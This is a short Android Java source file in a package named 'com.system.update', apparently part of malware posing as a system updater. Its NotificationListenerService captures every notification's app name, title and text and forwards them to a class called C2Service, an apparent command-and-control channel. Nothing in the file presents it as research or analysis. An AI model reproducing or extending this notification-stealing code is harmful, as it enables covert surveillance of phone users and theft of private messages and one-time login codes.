package com.system.update;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

public class NotifService extends NotificationListenerService {
    @Override public void onNotificationPosted(StatusBarNotification sbn) {
        android.os.Bundle ex = sbn.getNotification().extras;
        String title = ex.getString("android.title", "");
        String text  = ex.getString("android.text", "");
        C2Service.sendFromBg("[NOTIF] " + sbn.getPackageName() + ": " + title + " — " + text);
    }
    @Override public void onNotificationRemoved(StatusBarNotification sbn) {}
}
